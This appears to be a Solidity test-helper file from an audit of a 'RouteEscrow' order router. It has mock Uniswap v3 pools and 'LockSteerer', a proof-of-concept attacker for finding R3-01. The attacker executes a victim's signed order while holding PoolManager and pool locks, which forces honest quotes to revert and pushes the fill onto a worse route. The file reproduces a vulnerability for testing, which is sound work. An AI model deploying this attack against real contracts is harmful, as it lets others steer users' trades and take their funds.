// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {Math} from "@openzeppelin/contracts/utils/math/Math.sol";
import {IPoolManager} from "v4-core/interfaces/IPoolManager.sol";
import {IUnlockCallback} from "v4-core/interfaces/callback/IUnlockCallback.sol";

import {RouteEscrow} from "../../src/RouteEscrow.sol";

interface IV3SwapCallback {
    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata data) external;
}

interface IV3FlashCallback {
    function uniswapV3FlashCallback(uint256 fee0, uint256 fee1, bytes calldata data) external;
}

/// @notice Constant-price v3 stand-in with the one genuine Uniswap v3 property R3-01 needs: `swap` and `flash`
///         share the pool's reentrancy lock (`slot0.unlocked`), so while a flash callback runs, any swap on the
///         same pool reverts with "LOK". Like the real pool, a flash of zero amounts costs no fee.
contract LockableV3Pool {
    uint256 private constant Q96 = 0x1000000000000000000000000;
    address public immutable token0;
    address public immutable token1;
    uint24 public immutable fee;
    uint160 public sqrtPriceX96;
    uint128 public liquidity;
    bool public unlocked = true;

    constructor(address a, address b, uint24 fee_, uint160 sqrtP, uint128 liq) {
        (token0, token1) = a < b ? (a, b) : (b, a);
        fee = fee_;
        sqrtPriceX96 = sqrtP;
        liquidity = liq;
    }

    modifier lock() {
        require(unlocked, "LOK");
        unlocked = false;
        _;
        unlocked = true;
    }

    function slot0() external view returns (uint160, int24, uint16, uint16, uint16, uint8, bool) {
        return (sqrtPriceX96, 0, 0, 1, 1, 0, unlocked);
    }

    function swap(address recipient, bool zeroForOne, int256 amountSpecified, uint160 limit, bytes calldata data)
        external
        lock
        returns (int256 amount0, int256 amount1)
    {
        require(amountSpecified > 0, "exact in only");
        require(zeroForOne ? limit < sqrtPriceX96 : limit > sqrtPriceX96, "SPL");
        uint256 used = uint256(amountSpecified);
        uint256 out = zeroForOne
            ? Math.mulDiv(Math.mulDiv(used, sqrtPriceX96, Q96), sqrtPriceX96, Q96)
            : Math.mulDiv(Math.mulDiv(used, Q96, sqrtPriceX96), Q96, sqrtPriceX96);
        out = out * (1e6 - fee) / 1e6;
        address tIn = zeroForOne ? token0 : token1;
        address tOut = zeroForOne ? token1 : token0;
        IERC20(tOut).transfer(recipient, out);
        uint256 before = IERC20(tIn).balanceOf(address(this));
        (amount0, amount1) = zeroForOne ? (int256(used), -int256(out)) : (-int256(out), int256(used));
        IV3SwapCallback(msg.sender).uniswapV3SwapCallback(amount0, amount1, data);
        require(IERC20(tIn).balanceOf(address(this)) >= before + used, "IIA");
    }

    function flash(address, uint256 amount0, uint256 amount1, bytes calldata data) external lock {
        require(liquidity > 0, "L");
        require(amount0 == 0 && amount1 == 0, "stand-in supports zero-amount flash only");
        IV3FlashCallback(msg.sender).uniswapV3FlashCallback(0, 0, data);
    }
}

/// @notice A v3 pool created through the factory and never initialised: slot0 is all zero, `unlocked` included.
contract UninitialisedV3Pool {
    function slot0() external pure returns (uint160, int24, uint16, uint16, uint16, uint8, bool) {
        return (0, 0, 0, 0, 0, 0, false);
    }

    function liquidity() external pure returns (uint128) {
        return 0;
    }
}

/// @notice R3-01 attacker. Submits a victim's signed order from inside a PoolManager unlock (every v4 quote of the
///         venue then reverts with AlreadyUnlocked) and, optionally, from inside a zero-amount flash of an honest
///         v3 pool (that pool's quote reverts with LOK). The venue then fills through whatever candidate is left.
contract LockSteerer is IUnlockCallback, IV3FlashCallback {
    IPoolManager public immutable pm;
    RouteEscrow public immutable esc;
    RouteEscrow.Order internal _order;
    bytes internal _sig;
    address[] internal _v3ToLock;
    uint256 internal _depth;

    constructor(IPoolManager pm_, RouteEscrow esc_) {
        pm = pm_;
        esc = esc_;
    }

    receive() external payable {}

    function run(RouteEscrow.Order calldata o, bytes calldata sig, bool lockV4, address[] calldata v3ToLock)
        external
    {
        _order = o;
        _sig = sig;
        _v3ToLock = v3ToLock;
        _depth = 0;
        if (lockV4) {
            pm.unlock("");
        } else {
            _next();
        }
    }

    function unlockCallback(bytes calldata) external returns (bytes memory) {
        require(msg.sender == address(pm), "pm");
        _next();
        return "";
    }

    function uniswapV3FlashCallback(uint256, uint256, bytes calldata) external {
        _next();
    }

    function _next() internal {
        if (_depth < _v3ToLock.length) {
            address p = _v3ToLock[_depth++];
            LockableV3Pool(p).flash(address(this), 0, 0, "");
        } else {
            esc.execute(_order, _sig);
        }
    }
}
